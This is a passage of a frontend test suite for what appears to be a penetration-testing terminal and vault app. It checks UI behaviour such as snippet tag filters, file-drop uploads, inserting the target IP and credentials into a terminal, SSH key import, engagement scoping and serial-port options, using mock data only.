                autoRunWithoutPrompt: false,
              },
            ],
          }),
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // 1. Snippets Sidebar Tag Dropdown Filter
      fireEvent.click(screen.getByRole('button', { name: 'Quick Snippets Panel' }));
      expect(await screen.findByText('Port Sweep')).toBeInTheDocument();
      expect(screen.getByText('SUID Check')).toBeInTheDocument();

      const snipTagSelect = screen.getByLabelText('Filter Snippets by Tag');
      fireEvent.change(snipTagSelect, { target: { value: 'privesc' } });

      expect(screen.queryByText('Port Sweep')).not.toBeInTheDocument();
      expect(screen.getByText('SUID Check')).toBeInTheDocument();

      fireEvent.change(snipTagSelect, { target: { value: 'all' } });
      expect(screen.getByText('Port Sweep')).toBeInTheDocument();

      // 2. Chains Sidebar Tag Dropdown Filter + Search
      fireEvent.click(screen.getByRole('button', { name: 'Snippet Chains Panel' }));
      expect(await screen.findByText('Web Foothold Chain')).toBeInTheDocument();
      expect(screen.getByText('Internal Pivot Chain')).toBeInTheDocument();

      const chainTagSelect = screen.getByLabelText('Filter Chains by Tag');
      fireEvent.change(chainTagSelect, { target: { value: 'pivot' } });

      expect(screen.queryByText('Web Foothold Chain')).not.toBeInTheDocument();
      expect(screen.getByText('Internal Pivot Chain')).toBeInTheDocument();

      fireEvent.change(chainTagSelect, { target: { value: 'all' } });
      fireEvent.change(screen.getByLabelText('Filter Chains'), { target: { value: 'foothold' } });
      expect(screen.getByText('Web Foothold Chain')).toBeInTheDocument();
      expect(screen.queryByText('Internal Pivot Chain')).not.toBeInTheDocument();
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('uploads multiple files dropped directly onto a live terminal pane into its current working directory (F-49)', async () => {
    const getCwdMock = vi.fn().mockResolvedValue({
      path: '/opt/test',
      source: 'proc',
      canDrop: true,
      exact: true,
    });
    const uploadChunkMock = vi.fn().mockImplementation(
      async (uploadId: string, _sid: string, fileName: string) => ({
        uploadId,
        destPath: `/opt/test/${fileName}`,
        destDir: '/opt/test',
        fileName,
        bytesWritten: 5,
        done: true,
      })
    );

    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            locked: false,
            groups: [],
            hosts: [],
            identities: [],
            engagements: [],
          }),
          OpenLocalTerminal: async () => 'local-drop-1',
          GetSessionWorkingDir: getCwdMock,
          UploadDroppedFileChunkToSession: uploadChunkMock,
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // Open a local terminal tab from the launcher
      fireEvent.click(await screen.findByRole('button', { name: /PowerShell/i }));
      const pane = await screen.findByLabelText(/Pane Local/i);

      const file1 = new File(['hello'], 'caido-1.json', { type: 'application/json' });
      const file2 = new File(['world'], 'caido-2.txt', { type: 'text/plain' });

      fireEvent.dragEnter(pane, {
        dataTransfer: {
          types: ['Files'],
          files: [file1, file2],
        },
      });

      expect(await screen.findByText('DROP FILES TO UPLOAD INTO SHELL PWD')).toBeInTheDocument();
      expect(await screen.findByText('/opt/test')).toBeInTheDocument();

      fireEvent.drop(pane, {
        dataTransfer: {
          types: ['Files'],
          files: [file1, file2],
        },
      });

      await waitFor(() => {
        expect(uploadChunkMock).toHaveBeenCalledTimes(2);
      });
      expect(uploadChunkMock).toHaveBeenCalledWith(
        expect.any(String),
        'local-drop-1',
        'caido-1.json',
        expect.any(String),
        btoa('hello'),
        0,
        true
      );
      expect(uploadChunkMock).toHaveBeenCalledWith(
        expect.any(String),
        'local-drop-1',
        'caido-2.txt',
        expect.any(String),
        btoa('world'),
        0,
        true
      );
      expect(await screen.findByText('Uploaded 2 files -> /opt/test')).toBeInTheDocument();
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('intercepts Alt+I in capture phase when terminal helper textarea is focused and inserts active target IP (F-18, F-36)', async () => {
    const writeTerminalMock = vi.fn().mockResolvedValue(undefined);

    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            locked: false,
            groups: [],
            hosts: [
              {
                id: 'host-dc01',
                label: 'Internal DC01',
                address: '10.0.10.25',
                port: 22,
                username: 'operator',
                engagementId: 'eng-1',
              },
            ],
            keys: [],
            identities: [],
            proxyProfiles: [],
            snippets: [],
            totpRecords: [],
          }),
          ListEngagements: async () => [
            {
              id: 'eng-1',
              name: 'Internal DC01',
              mode: 'single',
              primaryHostId: 'host-dc01',
              activeTargetHostId: 'host-dc01',
              defaultDomain: 'corp.internal',
            },
          ],
          GetActiveEngagement: async () => ({
            id: 'eng-1',
            name: 'Internal DC01',
            mode: 'single',
            primaryHostId: 'host-dc01',
            activeTargetHostId: 'host-dc01',
            defaultDomain: 'corp.internal',
          }),
          OpenLocalTerminal: async () => 'local-keybind-1',
          WriteTerminal: writeTerminalMock,
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // Wait until active engagement target is loaded
      expect(await screen.findByTitle(/Insert Target IP \(10\.0\.10\.25\)/i)).toBeInTheDocument();

      // Open a local terminal tab
      fireEvent.click(await screen.findByRole('button', { name: /PowerShell/i }));
      const pane = await screen.findByLabelText(/Pane Local/i);

      // Simulate focus inside xterm.js helper textarea
      const helperTextarea = document.createElement('textarea');
      helperTextarea.className = 'xterm-helper-textarea';
      pane.appendChild(helperTextarea);
      helperTextarea.focus();

      // Press Alt+I directly on the xterm helper textarea
      const altIEvent = new KeyboardEvent('keydown', {
        key: 'i',
        code: 'KeyI',
        altKey: true,
        bubbles: true,
        cancelable: true,
      });
      helperTextarea.dispatchEvent(altIEvent);

      expect(altIEvent.defaultPrevented).toBe(true);
      await waitFor(() => {
        expect(writeTerminalMock).toHaveBeenCalledWith('local-keybind-1', '10.0.10.25');
      });

      // Verify Ctrl+2 switches Activity Bar to Snippets even while focused in xterm-helper-textarea
      const ctrl2Event = new KeyboardEvent('keydown', {
        key: '2',
        code: 'Digit2',
        ctrlKey: true,
        bubbles: true,
        cancelable: true,
      });
      helperTextarea.dispatchEvent(ctrl2Event);
      expect(ctrl2Event.defaultPrevented).toBe(true);
      expect(await screen.findByLabelText('Filter Snippets')).toBeInTheDocument();

      // Verify Alt+I injects active target IP directly into a focused form <input> (e.g. WinRM/search fields)
      const filterInput = screen.getByLabelText('Filter Snippets') as HTMLInputElement;
      filterInput.focus();
      const altIInputEvent = new KeyboardEvent('keydown', {
        key: 'i',
        code: 'KeyI',
        altKey: true,
        bubbles: true,
        cancelable: true,
      });
      filterInput.dispatchEvent(altIInputEvent);
      expect(altIInputEvent.defaultPrevented).toBe(true);
      await waitFor(() => {
        expect(filterInput.value).toBe('10.0.10.25');
      });
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('injects both username and masked secret from the Credentials sidebar into active terminal (F-36)', async () => {
    const writeTerminalMock = vi.fn().mockResolvedValue(undefined);
    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            locked: false,
            hosts: [{ id: 'host-dc01', label: 'DC01', address: '10.0.10.25', port: 22, username: 'ops' }],
            groups: [],
            identities: [],
            forwards: [],
            snippets: [],
            snippetChains: [],
          }),
          ListCredentials: async () => [
            {
              id: 'cred-1',
              label: 'Corp Admin',
              username: 'svc_admin',
              secret: 'SuperSecret!2026',
              realm: 'CORP',
              category: 'password',
            },
          ],
          OpenLocalTerminal: async () => 'local-cred-1',
          WriteTerminal: writeTerminalMock,
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // Open a local terminal tab
      fireEvent.click(await screen.findByRole('button', { name: /PowerShell/i }));
      await screen.findByLabelText(/Pane Local/i);

      // Open Credentials sidebar panel
      fireEvent.click(screen.getByRole('button', { name: 'Credentials Panel' }));
      expect(await screen.findByText('Corp Admin')).toBeInTheDocument();

      // Inject Username into active terminal
      fireEvent.click(screen.getByRole('button', { name: 'Insert username for Corp Admin' }));
      await waitFor(() => {
        expect(writeTerminalMock).toHaveBeenCalledWith('local-cred-1', 'svc_admin');
      });

      // Inject Secret into active terminal and ensure plaintext secret is NOT shown in status bar
      fireEvent.click(screen.getByRole('button', { name: 'Insert secret for Corp Admin' }));
      await waitFor(() => {
        expect(writeTerminalMock).toHaveBeenCalledWith('local-cred-1', 'SuperSecret!2026');
      });
      expect(screen.queryByText(/SuperSecret!2026/)).not.toBeInTheDocument();
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('lets the user select and save a specific Vault note file from the left Quick Notes drawer (F-17)', async () => {
    const saveNoteMock = vi.fn().mockResolvedValue(undefined);
    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            locked: false,
            hosts: [],
            groups: [],
            identities: [],
            forwards: [],
            snippets: [],
            snippetChains: [],
          }),
          ListNotes: async () => [
            {
              id: 'note-enum-1',
              hostId: '',
              engagementId: '',
              isFolder: false,
              title: 'Enum Checklist',
              type: 'markdown',
              body: 'user: _svc_backup_admin_',
              order: 1,
              createdAt: '2026-12-15T18:00:00Z',
              updatedAt: '2026-12-15T18:00:00Z',
            },
          ],
          SaveNote: saveNoteMock,
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      fireEvent.click(screen.getByRole('button', { name: 'Scratchpad and Notes Panel' }));
      const noteSelect = (await screen.findByLabelText('Select quick note file')) as HTMLSelectElement;
      await screen.findByRole('option', { name: 'Enum Checklist' });

      // Select existing Vault note file
      fireEvent.change(noteSelect, { target: { value: 'note-enum-1' } });
      const textarea = screen.getByPlaceholderText(/Paste loot, write command notes/i) as HTMLTextAreaElement;
      await waitFor(() => {
        expect(textarea.value).toBe('user: _svc_backup_admin_');
      });

      // Edit & save directly back to that note file
      fireEvent.change(textarea, { target: { value: 'user: _svc_backup_admin_\nport: 5985' } });
      fireEvent.click(screen.getByRole('button', { name: /^Save$/i }));

      await waitFor(() => {
        expect(saveNoteMock).toHaveBeenCalledWith(
          expect.objectContaining({
            id: 'note-enum-1',
            title: 'Enum Checklist',
            body: 'user: _svc_backup_admin_\nport: 5985',
          })
        );
      });
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('always displays detected network interface IPs on the footer bar and inserts on click', async () => {
    const writeTerminalMock = vi.fn().mockResolvedValue(undefined);
    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            locked: false,
            hosts: [],
            groups: [],
            identities: [],
            forwards: [],
            snippets: [],
            snippetChains: [],
          }),
          GetLocalNetworkIPs: async () => [
            { interface: 'VMware Network Adapter VMnet8', ip: '192.168.158.1', cidr: '192.168.158.1/24', isVpn: false },
            { interface: 'Ethernet 3', ip: '192.168.56.1', cidr: '192.168.56.1/24', isVpn: false },
            { interface: 'tun0', ip: '10.10.14.23', cidr: '10.10.14.23/23', isVpn: true },
            { interface: 'lo', ip: '127.0.0.1', cidr: '127.0.0.1/8', isVpn: false },
          ],
          OpenLocalTerminal: async () => 'local-footer-1',
          WriteTerminal: writeTerminalMock,
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // Open a local terminal so clicking a footer IP chip inserts into it
      fireEvent.click(await screen.findByRole('button', { name: /PowerShell/i }));
      await screen.findByLabelText(/Pane Local/i);

      const tunBtn = await screen.findByTitle(/tun0: 10\.10\.14\.23\/23 \[VPN\]/i);
      const vmnetBtn = screen.getByTitle(/VMware Network Adapter VMnet8: 192\.168\.158\.1\/24/i);
      const ethBtn = screen.getByTitle(/Ethernet 3: 192\.168\.56\.1\/24/i);
      expect(tunBtn).toBeInTheDocument();
      // Compact footer chips display short IDs + IPs only
      expect(vmnetBtn.textContent).toContain('VMnet8');
      expect(vmnetBtn.textContent).not.toContain('VMware Network Adapter');
      expect(ethBtn.textContent).toContain('eth3');
      expect(screen.queryByTitle(/lo: 127\.0\.0\.1/i)).not.toBeInTheDocument();

      // Hovering reveals the full interface name and CIDR popover
      fireEvent.mouseEnter(vmnetBtn);
      expect(await screen.findByRole('tooltip')).toHaveTextContent('VMware Network Adapter VMnet8');
      expect(screen.getByRole('tooltip')).toHaveTextContent('192.168.158.1/24');
      fireEvent.mouseLeave(vmnetBtn);

      fireEvent.click(tunBtn);
      await waitFor(() => {
        expect(writeTerminalMock).toHaveBeenCalledWith('local-footer-1', '10.10.14.23');
      });
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('supports inline SSH key generation and ~/.ssh/ import directly inside Add Host modal (F-04)', async () => {
    let storedKeys: Array<{ id: string; label: string; type: string; publicKey: string; fingerprint: string }> = [];
    const importFromFileMock = vi.fn().mockImplementation(async (label: string) => {
      const created = {
        id: 'key-from-disk-1',
        label: label || 'id_ed25519',
        type: 'ed25519',
        publicKey: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDiskKey disk',
        fingerprint: 'SHA256:DiskKeyFP',
      };
      storedKeys = [...storedKeys, created];
      return created;
    });
    const generateKeyMock = vi.fn().mockImplementation(async (label: string) => {
      const created = {
        id: 'key-generated-1',
        label,
        type: 'ed25519',
        publicKey: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGeneratedKey gen',
        fingerprint: 'SHA256:GeneratedKeyFP',
      };
      storedKeys = [...storedKeys, created];
      return created;
    });

    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            locked: false,
            hosts: [],
            groups: [],
            identities: [],
            keys: storedKeys,
            forwards: [],
            snippets: [],
            snippetChains: [],
          }),
          ListLocalSSHKeyFiles: async () => [
            { name: 'id_ed25519', path: '/home/operator/.ssh/id_ed25519', format: 'openssh', encrypted: false },
          ],
          ImportSSHKeyFromFile: importFromFileMock,
          GenerateSSHKey: generateKeyMock,
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      fireEvent.click(await screen.findByRole('button', { name: /\+ Host/i }));
      const authSelect = await screen.findByLabelText(/Host Auth Method/i);
      fireEvent.change(authSelect, { target: { value: 'key' } });

      // 1-click ~/.ssh/ chip imports and auto-selects key on host
      const diskChip = await screen.findByRole('button', { name: /id_ed25519/i });
      fireEvent.click(diskChip);

      await waitFor(() => {
        expect(importFromFileMock).toHaveBeenCalledWith('id_ed25519', '/home/operator/.ssh/id_ed25519', '');
        expect((screen.getByLabelText(/Host SSH Key/i) as HTMLSelectElement).value).toBe('key-from-disk-1');
      });

      // Inline + Generate Ed25519 creates key, auto-selects it, and shows public key preview
      fireEvent.change(screen.getByLabelText(/Host Label/i), { target: { value: 'TargetBox' } });
      fireEvent.click(screen.getByRole('button', { name: /Generate Ed25519/i }));

      await waitFor(() => {
        expect(generateKeyMock).toHaveBeenCalledWith('TargetBox (Ed25519)', 'ed25519', '');
        expect((screen.getByLabelText(/Host SSH Key/i) as HTMLSelectElement).value).toBe('key-generated-1');
        expect(screen.getByText(/AAAAC3NzaC1lZDI1NTE5AAAAIGeneratedKey/i)).toBeInTheDocument();
      });
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('defaults + Host and Clone User to active engagement and scopes sidebar tag counts to In-Scope Only', async () => {
    const savedHosts: Array<Record<string, unknown>> = [];
    const savedIdentities: Array<Record<string, unknown>> = [];
    const eng = {
      id: 'eng-surv',
      name: 'AlphaTarget',
      mode: 'multi',
      createdAt: '2026-01-01T00:00:00Z',
    };
    const hostsList = [
      {
        id: 'host-u1',
        label: 'AlphaTarget',
        address: '10.10.2.178',
        effectivePort: 22,
        effectiveUser: 'alice',
        groupId: '',
        identityId: 'id-u1',
        tags: ['target'],
        color: '',
        favorite: false,
        engagementId: 'eng-surv',
      },
      {
        id: 'host-other',
        label: 'OtherEngagementBox',
        address: '10.10.9.99',
        effectivePort: 22,
        effectiveUser: 'bob',
        groupId: '',
        identityId: 'id-other',
        tags: ['target'],
        color: '',
        favorite: false,
        engagementId: 'eng-other',
      },
    ];

    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            locked: false,
            hosts: [...hostsList],
            groups: [],
            identities: [
              { id: 'id-u1', label: 'AlphaTarget Identity', username: 'alice', authMethod: 'key', keyId: 'key-1' },
            ],
            keys: [
              { id: 'key-1', label: 'AlphaKey', type: 'ed25519', publicKey: 'ssh-ed25519 AAAA', fingerprint: 'SHA256:Alpha' },
            ],
            forwards: [],
            snippets: [],
            snippetChains: [],
          }),
          ListEngagements: async () => [eng],
          GetActiveEngagement: async () => eng,
          SaveIdentity: async (ident: Record<string, unknown>) => {
            savedIdentities.push(ident);
          },
          SaveHost: async (host: Record<string, unknown>) => {
            savedHosts.push(host);
            hostsList.push({
              id: String(host.id),
              label: String(host.label),
              address: String(host.address),
              effectivePort: Number(host.port) || 22,
              effectiveUser: String(savedIdentities[savedIdentities.length - 1]?.username || 'root'),
              groupId: '',
              identityId: String(host.identityId || ''),
              tags: (host.tags as string[]) || [],
              color: '',
              favorite: false,
              engagementId: String(host.engagementId || ''),
            });
          },
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // Sidebar tag bar counts only in-scope hosts (1, not 2!)
      expect(await screen.findByRole('button', { name: /^All \(1\)$/i })).toBeInTheDocument();
      expect(screen.getByRole('button', { name: /^#target \(1\)$/i })).toBeInTheDocument();

      // Clicking + Host pre-selects active engagement automatically
      fireEvent.click(screen.getByRole('button', { name: /\+ Host/i }));
      expect((await screen.findByLabelText(/Host Engagement/i) as HTMLSelectElement).value).toBe('eng-surv');
      fireEvent.click(screen.getByRole('button', { name: /^Cancel$/i }));

      // Clicking "Add another user" clones IP, port, tags & engagement with fresh user/identity
      fireEvent.click(screen.getByRole('button', { name: /Add another user for AlphaTarget/i }));
      expect((await screen.findByLabelText(/Host IP or Hostname/i) as HTMLInputElement).value).toBe('10.10.2.178');
      expect((screen.getByLabelText(/Host Engagement/i) as HTMLSelectElement).value).toBe('eng-surv');
      expect((screen.getByLabelText(/Host Username/i) as HTMLInputElement).value).toBe('');

      fireEvent.change(screen.getByLabelText(/Host Label/i), { target: { value: 'AlphaTarget (root)' } });
      fireEvent.change(screen.getByLabelText(/Host Username/i), { target: { value: 'root' } });
      fireEvent.click(screen.getByRole('button', { name: /^Save Host$/i }));

      await waitFor(() => {
        expect(savedHosts).toHaveLength(1);
        expect(savedHosts[0].engagementId).toBe('eng-surv');
        expect(screen.getByText('root@10.10.2.178:22')).toBeInTheDocument();
        expect(screen.getByText('alice@10.10.2.178:22')).toBeInTheDocument();
        expect(screen.getByRole('button', { name: /^All \(2\)$/i })).toBeInTheDocument();
      });
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('surfaces orphaned hosts from deleted engagements in Casual Mode so they can always be seen and deleted (F-01, F-36)', async () => {
    const deleteHostMock = vi.fn().mockResolvedValue(undefined);
    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            locked: false,
            hosts: [
              {
                id: 'host-orphan-1',
                label: 'GhostHost',
                address: '10.10.5.55',
                effectivePort: 22,
                effectiveUser: 'ghost',
                groupId: '',
                identityId: '',
                tags: ['target'],
                color: '',
                favorite: false,
                engagementId: 'eng-already-deleted',
              },
            ],
            groups: [],
            identities: [],
            keys: [],
            forwards: [],
            snippets: [],
            snippetChains: [],
          }),
          ListEngagements: async () => [],
          GetActiveEngagement: async () => null,
          DeleteHost: deleteHostMock,
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // Even with 0 engagements and Casual Mode active, the orphaned host is immediately visible and marked UNLINKED
      expect(await screen.findByText('GhostHost')).toBeInTheDocument();
      expect(screen.getByText('ghost@10.10.5.55:22')).toBeInTheDocument();
      expect(screen.getByText(/UNLINKED/i)).toBeInTheDocument();

      fireEvent.click(screen.getByRole('button', { name: /Delete GhostHost/i }));
      await waitFor(() => {
        expect(deleteHostMock).toHaveBeenCalledWith('host-orphan-1');
      });
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('toggles live Serial ECHO and LineEnding options, excludes localEcho from RX analyzer, and reports SetSerialSessionOptions errors (F-23)', async () => {
    const runtimeListeners = new Map<string, (payload: unknown) => void>();
    const setSerialOptsMock = vi.fn().mockResolvedValue(undefined);
    const writeTerminalMock = vi.fn().mockRejectedValue(new Error('port write failed'));

    const prevRuntime = (window as unknown as { runtime?: unknown }).runtime;
    const prevGo = (window as unknown as { go?: unknown }).go;

    (window as unknown as { runtime?: unknown }).runtime = {
      EventsOn: (ev: string, cb: (data: unknown) => void) => {
        runtimeListeners.set(ev, cb);
        return () => {
          runtimeListeners.delete(ev);
        };
      },
    };
    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            milestone: 'M1-4',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: true,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            groups: [],
            hosts: [],
            identities: [],
            keys: [],
            forwards: [],
            snippets: [],
            snippetChains: [],
          }),
          ListSerialPorts: async () => [
            {
              port: 'COM4',
              description: 'USB UART',
              deviceType: 'USB-UART Adapter',
              isUsb: true,
              isConnected: true,
            },
          ],
          ConnectSerial: async () => 'serial-live-1',
          SetSerialSessionOptions: setSerialOptsMock,
          WriteTerminal: writeTerminalMock,
          ResizeTerminal: async () => {},
          DisconnectSession: async () => {},
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // Open Serial Modal, enable Local Echo, connect
      const toolsBtn = screen.getByRole('button', { name: /Terminals/i });
      fireEvent.mouseEnter(toolsBtn);
      fireEvent.click(screen.getByRole('menuitem', { name: /Hardware Bus & UART Logic/i }));
      await waitFor(() => {
        expect(screen.getByRole('dialog', { name: 'Serial Connection' })).toBeInTheDocument();
      });
      fireEvent.click(screen.getByRole('button', { name: /Advanced Parameters/i }));
      fireEvent.click(screen.getByLabelText('Local Echo'));
      fireEvent.click(screen.getByRole('button', { name: /Connect Serial/i }));

      const echoBtn = await screen.findByRole('button', {
        name: 'Toggle Local Echo for Serial (COM4 @ 115200)',
      });
      const leBtn = screen.getByRole('button', {
        name: 'Line Ending for Serial (COM4 @ 115200)',
      });
      expect(echoBtn).toHaveClass('active');
      expect(leBtn).toHaveTextContent('CRLF');

      // Toggle ECHO off and cycle line ending CRLF -> LF -> CR -> CRLF
      fireEvent.click(echoBtn);
      await waitFor(() => {
        expect(setSerialOptsMock).toHaveBeenCalledWith('serial-live-1', false, 'crlf');
        expect(echoBtn).not.toHaveClass('active');
      });

      fireEvent.click(leBtn);
      await waitFor(() => {
        expect(setSerialOptsMock).toHaveBeenCalledWith('serial-live-1', false, 'lf');
        expect(leBtn).toHaveTextContent('LF');
      });
      fireEvent.click(leBtn);
      await waitFor(() => {
        expect(setSerialOptsMock).toHaveBeenCalledWith('serial-live-1', false, 'cr');
        expect(leBtn).toHaveTextContent('CR');
      });

      // Open Signal Analyzer and verify localEcho events do NOT inflate RX count
      fireEvent.click(
        screen.getByRole('button', { name: 'Toggle Signal Analyzer for Serial (COM4 @ 115200)' })
      );
      expect(screen.getByText('Captured: 0 pkts (RX 0 / TX 0)')).toBeInTheDocument();

      const onData = runtimeListeners.get('terminal:data');
      expect(onData).toBeDefined();
      act(() => {
        onData?.({ sessionId: 'serial-live-1', data: 'AT\r\n', localEcho: true });
      });
      expect(screen.getByText('Captured: 0 pkts (RX 0 / TX 0)')).toBeInTheDocument();

      act(() => {
        onData?.({ sessionId: 'serial-live-1', data: 'OK', localEcho: false });
      });
      expect(screen.getByText('Captured: 2 pkts (RX 2 / TX 0)')).toBeInTheDocument();

      // Trigger SetSerialSessionOptions failure and confirm status bar reports the error instead of swallowing it.
      setSerialOptsMock.mockRejectedValueOnce(new Error('port write failed'));
      fireEvent.click(echoBtn);
      await waitFor(() => {
        expect(screen.getByText(/Failed to update local echo: port write failed/i)).toBeInTheDocument();
      });
      expect(echoBtn).not.toHaveClass('active');
    } finally {
      (window as unknown as { runtime?: unknown }).runtime = prevRuntime;
      (window as unknown as { go?: unknown }).go = prevGo;
    }
  });

  it('does not re-read session log or spam re-renders on terminal:data while SessionLogsModal is open (F-21, F-23)', async () => {
    const prevRuntime = (window as unknown as { runtime?: unknown }).runtime;
    const prevGo = (window as unknown as { go?: unknown }).go;
    const runtimeListeners = new Map<string, (payload: unknown) => void>();
    const readSessionLogMock = vi.fn(async () => '[2026-12-27 20:00:00.000] boot ok\n[2026-12-27 20:00:01.000] ready');

    (window as unknown as { runtime?: unknown }).runtime = {
      EventsOn: (ev: string, cb: (payload: unknown) => void) => {
        runtimeListeners.set(ev, cb);
        return () => {
          runtimeListeners.delete(ev);
        };
      },
    };
    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            milestone: 'M1-4',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: true,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            groups: [],
            hosts: [],
            identities: [],
            keys: [],
            forwards: [],
            snippets: [],
            snippetChains: [],
          }),
          ListSessionLogs: async () => [
            {
              id: 'log-perf-1',
              sessionId: 'serial-live-1',
              hostId: '',
              hostLabel: 'Dump Target',
              startedAt: '2026-12-27 20:00:00 UTC',
              filePath: '/tmp/dump.log',
              byteCount: 64,
              lineCount: 2,
              active: true,
            },
          ],
          ReadSessionLog: readSessionLogMock,
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      fireEvent.click(screen.getByRole('button', { name: /Intel & Keys/i }));
      fireEvent.click(screen.getByRole('menuitem', { name: /Session Logs & Recordings/i }));

      const logsDialog = await screen.findByRole('dialog', { name: 'Session Logs & Recordings' });
      expect(await within(logsDialog).findByText(/boot ok/)).toBeInTheDocument();
      expect(readSessionLogMock).toHaveBeenCalledTimes(1);

      const onData = runtimeListeners.get('terminal:data');
      expect(onData).toBeDefined();
      act(() => {
        for (let i = 0; i < 25; i += 1) {
          onData?.({ sessionId: 'ssh-1', data: `ssh-chunk-${i}\r\n` });
          onData?.({ sessionId: 'serial-live-1', data: `serial-chunk-${i}\r\n` });
        }
      });

      await waitFor(() => {
        expect(readSessionLogMock).toHaveBeenCalledTimes(1);
      });
    } finally {
      (window as unknown as { runtime?: unknown }).runtime = prevRuntime;
      (window as unknown as { go?: unknown }).go = prevGo;
    }
  });
});
